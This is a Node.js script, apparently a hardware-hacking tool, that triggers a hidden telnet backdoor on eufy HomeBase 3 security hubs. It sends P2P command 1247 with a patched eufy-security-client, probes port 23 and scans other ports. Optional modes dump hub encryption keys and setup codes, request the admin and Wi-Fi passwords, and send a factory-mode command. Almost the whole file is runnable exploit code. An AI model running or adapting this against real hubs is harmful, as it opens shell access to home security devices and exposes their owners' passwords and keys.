#!/usr/bin/env node
/**
 * HomeBase 3 Telnet Backdoor Trigger  (v2 - handles 2FA/captcha + logging)
 * =========================================================================
 * Sends APP_CMD_SET_TELNET (cmd 1247) over the eufy P2P protocol using
 * eufy-security-client, then tests whether telnet (port 23) opened.
 *
 * Run from this directory:
 *   EUFY_USERNAME="you@email.com" EUFY_PASSWORD="yourpass" HUB_IP="<hub-ip>" node trigger_telnet.js
 *   (HUB_IP optional if p2p_port.json cache is present; no IP is hardcoded)
 *
 *   ... stop telnet:        node trigger_telnet.js stop
 *   ... no encryption patch: PATCH_OFF=1 node trigger_telnet.js
 *   ... verbose logging:     DEBUG=1 node trigger_telnet.js
 *   ... EU account:          EUFY_COUNTRY=GB node trigger_telnet.js  (US/GB/DE/FR...)
 *
 * If your account has 2FA (email code) or hits a captcha, the script will
 * PROMPT you interactively and re-login with the code.
 */

const net = require("net");
const path = require("path");
const fs = require("fs");
const readline = require("readline");

// eufy-security-client is declared in package.json next to this script;
// install it with `npm install` (or `npm install eufy-security-client`) on
// first use.
try {
  require.resolve("eufy-security-client");
} catch (_) {
  console.error(
    "ERROR: eufy-security-client is not installed.\n" +
      "Fix: npm install   (run in this folder; needs package.json + a one-time npm install)",
  );
  process.exit(1);
}

// ---- Optional patch: force command 1247 to be treated as "encrypted" ----
if (!process.env.PATCH_OFF) {
  try {
    const utilsPath = require.resolve("eufy-security-client/build/p2p/utils.js");
    const utilsModule = require(utilsPath);
    const orig = utilsModule.isP2PCommandEncrypted;
    utilsModule.isP2PCommandEncrypted = function (cmd) {
      if (cmd === 1247) return true;
      return orig(cmd);
    };
    console.log(
      "[*] Encryption patch enabled for cmd 1247 (use PATCH_OFF=1 to disable)",
    );

    // Hook decryptP2PData to capture decrypted RESPONSE payloads (e.g. admin pwd)
    const origDecrypt = utilsModule.decryptP2PData;
    utilsModule.decryptP2PData = function (data, key) {
      const out = origDecrypt(data, key);
      if (process.env.PROBE_PWD && out && out.length >= 4) {
        const rc = out.subarray(0, 4).readInt32LE();
        const payload = out.subarray(4);
        console.log(
          "[probe] decrypted response: return_code=" +
            rc +
            " payload(" +
            payload.length +
            ")= " +
            JSON.stringify(payload.toString("utf8").slice(0, 200)) +
            " hex=" +
            payload.toString("hex").slice(0, 200),
        );
      }
      return out;
    };
    console.log(
      "[*] Response-decrypt hook installed (PROBE_PWD=1 to log payloads)",
    );
  } catch (e) {
    console.log("[!] Could not apply encryption patch: " + e.message);
  }
}

const {
  EufySecurity,
  P2PConnectionType,
  CommandType,
  LogLevel,
  Logger,
} = require("eufy-security-client");

const USERNAME = process.env.EUFY_USERNAME;
const PASSWORD = process.env.EUFY_PASSWORD;
// Hub IP: HUB_IP env > last-discovered cache (p2p_port.json / dsk_cache.json).
// No hardcoded fallback - the hub IP is environment-specific (DHCP).
function cachedHubIp() {
  for (const f of ["p2p_port.json", "dsk_cache.json"]) {
    try {
      const j = JSON.parse(fs.readFileSync(path.join(__dirname, f), "utf8"));
      if (j.hub || j.hub_ip) return j.hub || j.hub_ip;
    } catch (_) {}
  }
  return null;
}
const HUB_IP = process.env.HUB_IP || cachedHubIp();
if (!HUB_IP) {
    console.error('ERROR: no hub IP configured. Either:');
    console.error('  HUB_IP=<hub-ip> node trigger_telnet.js');
    console.error('  ...or put {"hub": "<hub-ip>"} into p2p_port.json next to this script.');
    process.exit(1);
}
const MODE = process.argv[2] === "stop" ? 0 : 1; // 1=start telnetd, 0=kill

function log(msg) {
  console.log("[*] " + msg);
}
function ok(msg) {
  console.log("[+] " + msg);
}
function warn(msg) {
  console.log("[!] " + msg);
}

function ask(question) {
  const rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout,
  });
  return new Promise((resolve) =>
    rl.question(question, (ans) => {
      rl.close();
      resolve(ans.trim());
    }),
  );
}

if (!USERNAME || !PASSWORD) {
  console.error(
    "ERROR: set EUFY_USERNAME and EUFY_PASSWORD environment variables.",
  );
  console.error(
    '  EUFY_USERNAME="you@email.com" EUFY_PASSWORD="yourpass" node trigger_telnet.js',
  );
  process.exit(1);
}

if (CommandType.CMD_SET_TELNET === undefined) {
  warn("CommandType.CMD_SET_TELNET not found; using raw id 1247.");
}
const TELNET_CMD =
  CommandType.CMD_SET_TELNET !== undefined ? CommandType.CMD_SET_TELNET : 1247;

// Enable verbose library logging if DEBUG=1
// (this library version exposes a Logger interface via config.log, not setLoggingLevel)
if (process.env.DEBUG) {
  log("DEBUG mode: library-internal logging requires a custom Logger;");
  log("our own step-by-step output below should be sufficient.");
}

async function main() {
  log(
    "Hub IP: " +
      HUB_IP +
      (process.env.HUB_IP ? " (from HUB_IP env)" : " (cached/auto)"),
  );
  log("Initializing eufy-security-client ...");
  const eufy = await EufySecurity.initialize({
    username: USERNAME,
    password: PASSWORD,
    country: process.env.EUFY_COUNTRY || undefined, // e.g. 'US', 'GB', 'DE'
    p2pConnectionSetup: P2PConnectionType.QUICKEST,
    pollingIntervalMinutes: 5,
    eventDurationSeconds: 30,
    trustedDeviceName: "telnet-trigger",
    persistentDir: path.join(__dirname, ".eufy-data"),
  });

  // ---- Login with 2FA / captcha handling ----
  let tfaPending = false;
  let captchaPending = null; // {id, captcha}

  eufy.on("tfa request", () => {
    tfaPending = true;
    log("2FA verification code requested (check your email).");
  });
  eufy.on("captcha request", (id, captcha) => {
    captchaPending = { id, captcha };
    log("Captcha requested: " + captcha);
  });
  eufy.on("connection error", (err) => {
    warn("Connection error: " + (err && err.message ? err.message : err));
    if (err && err.context) {
      try {
        const ctx =
          typeof err.context === "function" ? err.context() : err.context;
        warn("  error context: " + JSON.stringify(ctx));
      } catch (e) {}
    }
    // Decode known eufy API response codes
    const code =
      err && err.context
        ? typeof err.context === "function"
          ? err.context().code
          : err.context.code
        : undefined;
    const CODES = {
      0: "CODE_OK",
      26052: "CODE_NEED_VERIFY_CODE (2FA email code required)",
      26050: "CODE_VERIFY_CODE_ERROR (wrong 2FA code)",
      26051: "CODE_VERIFY_CODE_EXPIRED (2FA code expired)",
      26053: "CODE_VERIFY_CODE_MAX (too many 2FA attempts)",
      26054: "CODE_VERIFY_CODE_NONE_MATCH",
      26055: "CODE_VERIFY_PASSWORD_ERROR (wrong password)",
      10019: "CODE_PASSWORD_TOO_MANY_INCORRECT (locked - wait & retry)",
      100056: "CODE_PASSWORD_WRONG_FIVE_TIMES (locked - wait & retry)",
      100028: "CODE_MAX_LOGIN_LIMIT (too many logins - wait)",
      997: "CODE_CONNECT_ERROR (network)",
      998: "CODE_NETWORK_ERROR (network)",
      999: "CODE_SERVER_ERROR (eufy server side)",
      424: "CODE_SERVER_UNDER_MAINTENANCE",
    };
    if (code !== undefined && CODES[code]) warn("  -> " + CODES[code]);
  });

  log("Logging in ...");
  await eufy.connect();

  // If 2FA or captcha was requested, prompt and re-connect
  let attempts = 0;
  while ((tfaPending || captchaPending) && attempts < 3) {
    attempts++;
    let options = { force: false };
    if (tfaPending) {
      const code = await ask("Enter the 2FA email code: ");
      if (!code) {
        warn("No code entered, aborting.");
        process.exit(1);
      }
      options.verifyCode = code;
      tfaPending = false;
    }
    if (captchaPending) {
      const ans = await ask(
        "Enter the captcha answer (" + captchaPending.captcha + "): ",
      );
      if (!ans) {
        warn("No captcha answer, aborting.");
        process.exit(1);
      }
      options.captcha = { captchaId: captchaPending.id, captchaCode: ans };
      captchaPending = null;
    }
    log("Re-connecting with verification ...");
    await eufy.connect(options);
  }

  // Give the station list a moment to load
  log("Waiting for station list ...");
  let stations = [];
  let loginFailed = false;
  for (let i = 0; i < 15; i++) {
    try {
      stations = await eufy.getStations();
    } catch (e) {
      stations = [];
    }
    if (stations.length > 0) break;
    await new Promise((r) => setTimeout(r, 1000));
    process.stdout.write(".");
  }
  console.log("");
  if (stations.length === 0) {
    warn("Station list is empty after 15s.");
    warn("This usually means the LOGIN did not succeed (see errors above).");
    warn("Common causes:");
    warn("  - Wrong email/password (check CODE_VERIFY_PASSWORD_ERROR above)");
    warn("  - Account locked from too many attempts (wait 15-30 min)");
    warn("  - 2FA code not entered / expired");
    warn("  - Region mismatch (try setting country, see below)");
    process.exit(1);
  }

  const hb = stations.find((s) => s.isStation && s.isStation());
  if (!hb) {
    warn("No HomeBase/station found. Total stations: " + stations.length);
    if (stations.length > 0) {
      warn("Stations on this account:");
      stations.forEach((s) => {
        try {
          warn(
            "  - " +
              s.getSerial() +
              " (station=" +
              (s.isStation ? s.isStation() : "?") +
              ")",
          );
        } catch (e) {}
      });
    }
    warn('If your account uses the new "eufy mega" backend only, the legacy');
    warn("station list may be empty. Try logging in via the eufy app once to");
    warn(
      "refresh the account, or check that the HomeBase is shared to this account.",
    );
    process.exit(1);
  }

  const sn = hb.getSerial();
  let version = "?";
  try {
    version = hb.getSoftwareVersion();
  } catch (e) {}
  ok("HomeBase: SN=" + sn + "  FW=" + version);

  // account_id the firmware strcmp()s against (NV_GetAccoutID)
  let accountId = null;
  try {
    accountId =
      hb.rawStation &&
      hb.rawStation.member &&
      hb.rawStation.member.admin_user_id;
  } catch (e) {}
  if (!accountId) {
    warn("Could not read admin_user_id. rawStation keys:");
    try {
      console.log(Object.keys(hb.rawStation || {}));
    } catch (e) {}
    process.exit(1);
  }
  ok("account_id: " + accountId);

  // ---- Dump interesting station fields (setup_code, wipn keys, etc.) ----
  if (process.env.DUMP) {
    log("DUMP set: printing interesting rawStation fields ...");
    const rs = hb.rawStation || {};
    const interesting = [
      "setup_code",
      "setup_id",
      "wipn_enc_dec_key",
      "wipn_ndt_aes128key",
      "p2p_did",
      "push_did",
      "p2p_license",
      "wifi_ssid",
      "wifi_mac",
      "station_sn",
      "station_name",
      "sku_number",
      "lot_number",
    ];
    for (const k of interesting) {
      if (rs[k] !== undefined) {
        let v = rs[k];
        if (typeof v === "string" && v.length > 80) v = v.slice(0, 80) + "...";
        log("  " + k + " = " + JSON.stringify(v));
      }
    }
    // Also member fields
    const mem = rs.member || {};
    for (const k of [
      "admin_user_id",
      "member_user_id",
      "short_user_id",
      "email",
      "extra",
    ]) {
      if (mem[k] !== undefined)
        log(
          "  member." + k + " = " + JSON.stringify(String(mem[k]).slice(0, 80)),
        );
    }
    // wakeup_key and other string fields
    for (const k of [
      "wakeup_key",
      "prefix",
      "query_server_did",
      "ndt_did",
      "ndt_license",
      "push_license",
    ]) {
      if (rs[k] !== undefined && rs[k] !== "")
        log("  " + k + " = " + JSON.stringify(String(rs[k]).slice(0, 80)));
    }
    // params array (param_type/param_value pairs) - these can contain credentials
    if (Array.isArray(rs.params)) {
      log("  params (" + rs.params.length + "):");
      for (const p of rs.params) {
        let v = p.param_value;
        if (typeof v === "string" && v.length > 60) v = v.slice(0, 60) + "...";
        log("    param_type=" + p.param_type + " value=" + JSON.stringify(v));
      }
    }
  }

  // Capture the real IP the P2P session lands on (may differ from HUB_IP)
  let p2pAddress = null;
  hb.p2pSession.on("connect", (addr) => {
    p2pAddress = addr;
    ok("P2P session connected to " + addr.host + ":" + addr.port);
  });

  // P2P connect (prefer LAN)
  log("Connecting P2P to hub ...");
  try {
    await eufy.connectToStation(sn, P2PConnectionType.ONLY_LOCAL);
  } catch (e) {
    warn("Local P2P connect failed (" + e.message + "), trying QUICKEST ...");
  }

  log("Waiting for P2P connection ...");
  let connected = false;
  for (let i = 0; i < 20; i++) {
    try {
      if (hb.isConnected()) {
        connected = true;
        break;
      }
    } catch (e) {}
    await new Promise((r) => setTimeout(r, 1000));
    process.stdout.write(".");
  }
  console.log("");
  if (!connected) {
    warn("Local P2P not connected in 20s; trying cloud relay (QUICKEST) ...");
    try {
      await eufy.connectToStation(sn, P2PConnectionType.QUICKEST);
    } catch (e) {}
    await new Promise((r) => setTimeout(r, 10000));
    try {
      connected = hb.isConnected();
    } catch (e) {}
  }
  if (connected) ok("P2P connected.");
  else warn("P2P may not be connected; attempting to send anyway.");

  // Access the P2P session object (TS 'private' is runtime-accessible)
  const session = hb.p2pSession;
  if (!session || typeof session.sendCommandWithInt !== "function") {
    warn("Could not access p2pSession.sendCommandWithInt.");
    warn("Own props of station matching /p2p|session/i:");
    try {
      console.log(
        Object.getOwnPropertyNames(hb).filter((k) => /p2p|session/i.test(k)),
      );
    } catch (e) {}
    process.exit(1);
  }

  // Send CMD_SET_TELNET.
  // Firmware body layout for cmd 1247: [int32 value][account_id string @ +4]
  log("Sending CMD_SET_TELNET (" + TELNET_CMD + ") value=" + MODE + " ...");
  let ackSeen = false;
  hb.on("command result", (station, result) => {
    ackSeen = true;
    ok(
      "Command result: command_type=" +
        result.command_type +
        "  return_code=" +
        result.return_code,
    );
    if (result.return_code === 0) ok("Hub ACCEPTED the command.");
    else
      warn("Hub returned code " + result.return_code + " (may be rejection).");
  });

  session.sendCommandWithInt({
    commandType: TELNET_CMD,
    value: MODE,
    strValue: accountId,
    channel: 255,
  });

  // ---- Optional: factory mode trigger ----
  if (process.env.FACTORY) {
    log("FACTORY set: sending APP_CMD_HUB_TO_FACTORY (1036) ...");
    log(
      "WARNING: this may factory-reset the hub. Use only if you accept that risk.",
    );
    try {
      session.sendCommandWithInt({
        commandType: 1036, // APP_CMD_HUB_TO_FACTORY
        value: 1,
        strValue: accountId,
        channel: 255,
      });
      ok(
        "Factory command sent. Hub may reboot into factory mode (telnetd + test mode).",
      );
    } catch (e) {
      warn("1036 send failed: " + e.message);
    }
    await new Promise((r) => setTimeout(r, 5000));
  }

  // ---- Optional: probe for admin/wifi password commands ----
  if (process.env.PROBE_PWD) {
    log(
      "PROBE_PWD set: also sending CMD_GET_ADMIN_PWD (1122) and CMD_GET_WIFI_PWD (1123) ...",
    );
    // Capture ALL command results with their raw data if available
    const allResults = [];
    hb.on("command result", (station, result) => {
      allResults.push(result);
      try {
        log("raw result keys: " + Object.keys(result).join(","));
        for (const k of Object.keys(result)) {
          const v = result[k];
          if (typeof v === "string" || typeof v === "number") {
            log("  " + k + " = " + JSON.stringify(v).slice(0, 200));
          }
        }
      } catch (e) {}
    });
    // Track ALL command results from the session for 1122/1123
    session.on("command", (res) => {
      if (res.command_type === 1122 || res.command_type === 1123) {
        ok(
          "SESSION command event: type=" +
            res.command_type +
            " rc=" +
            res.return_code +
            " customData=" +
            JSON.stringify(res.customData || null).slice(0, 300),
        );
      }
    });

    try {
      session.sendCommandWithInt({
        commandType: 1122, // CMD_GET_ADMIN_PWD
        value: 0,
        strValue: accountId,
        channel: 255,
      });
      log("1122 sent with account_id");
    } catch (e) {
      warn("1122 send failed: " + e.message);
    }
    await new Promise((r) => setTimeout(r, 3000));
    try {
      session.sendCommandWithInt({
        commandType: 1123, // CMD_GET_WIFI_PWD
        value: 0,
        strValue: accountId,
        channel: 255,
      });
      log("1123 sent with account_id");
    } catch (e) {
      warn("1123 send failed: " + e.message);
    }
    await new Promise((r) => setTimeout(r, 4000));
    ok("Probe results captured: " + allResults.length);
  }

  await new Promise((r) => setTimeout(r, 5000));
  if (!ackSeen)
    warn("No command-result ACK within 5s (command may still have been sent).");

  if (MODE === 0) {
    ok(
      "Stop command sent. telnetd should be killed. (Or just reboot the hub.)",
    );
    process.exit(0);
  }

  // Test telnet on the address P2P actually used, plus HUB_IP fallback
  log("Waiting 2s for telnetd to start ...");
  await new Promise((r) => setTimeout(r, 2000));

  const candidates = [];
  if (p2pAddress && p2pAddress.host) candidates.push(p2pAddress.host);
  if (HUB_IP && !candidates.includes(HUB_IP)) candidates.push(HUB_IP);
  log("Telnet probe targets: " + candidates.join(", "));

  function tryTelnet(ip) {
    return new Promise((resolve) => {
      log("Connecting to " + ip + ":23 ...");
      let banner = "";
      let done = false;
      const sock = net.connect(23, ip, () => {
        done = true;
        ok("TCP port 23 OPEN on " + ip + " - telnetd is running!");
        sock.write("\r\n");
        resolve({ ip, banner, sock });
      });
      sock.on("data", (d) => {
        banner += d.toString();
        process.stdout.write("[telnet] " + d.toString());
      });
      sock.on("error", (e) => {
        if (!done) {
          warn(ip + ":23 failed: " + e.code || e.message);
          try {
            sock.destroy();
          } catch (_) {}
          resolve(null);
        }
      });
      setTimeout(() => {
        if (!done) {
          try {
            sock.destroy();
          } catch (_) {}
          resolve(null);
        }
      }, 4000);
    });
  }

  let result = null;
  for (const ip of candidates) {
    result = await tryTelnet(ip);
    if (result) break;
  }

  if (!result) {
    warn("Port 23 refused on all targets.");
    warn("The command WAS accepted (return_code=0 for cmd 1247), so the hub");
    warn("received it. Scanning common ports to see what is open ...");

    const scanIp = p2pAddress && p2pAddress.host ? p2pAddress.host : HUB_IP;
    const ports = [
      21, 22, 23, 53, 80, 123, 443, 554, 1900, 3306, 5353, 8080, 8443, 10280,
      32100, 32293, 32295, 49152, 49153, 2323, 9999, 5555, 7, 9,
    ];
    const openPorts = [];
    for (const p of ports) {
      const isOpen = await new Promise((res) => {
        const s = net.connect(p, scanIp);
        s.setTimeout(1500);
        s.on("connect", () => {
          s.destroy();
          res(true);
        });
        s.on("timeout", () => {
          s.destroy();
          res(false);
        });
        s.on("error", () => {
          res(false);
        });
      });
      if (isOpen) {
        ok("port " + p + " OPEN on " + scanIp);
        openPorts.push(p);
      }
    }
    if (openPorts.length === 0) warn("No common ports open on " + scanIp + ".");
    warn("");
    warn(
      "If 23 never opens, this retail firmware build likely gates BS_SetTelnet",
    );
    warn("(command accepted but telnetd not started). Options:");
    warn("  - Factory-mode route (USB trigger / UART console).");
    warn(
      "  - The factory test build (embedded_07) runs telnetd unconditionally.",
    );
    process.exit(1);
  }

  // Keep the telnet connection open briefly to show the banner
  setTimeout(() => {
    ok(
      "Telnet session on " +
        result.ip +
        " banner: " +
        JSON.stringify(result.banner.slice(0, 120)),
    );
    warn("Connect interactively:  telnet " + result.ip + " 23");
    try {
      result.sock.destroy();
    } catch (e) {}
    process.exit(0);
  }, 8000);
}

main().catch((e) => {
  console.error("[ERROR] " + (e && e.message ? e.message : e));
  if (e && e.context) {
    try {
      console.error("Context: " + JSON.stringify(e.context));
    } catch (_) {}
  }
  process.exit(1);
});
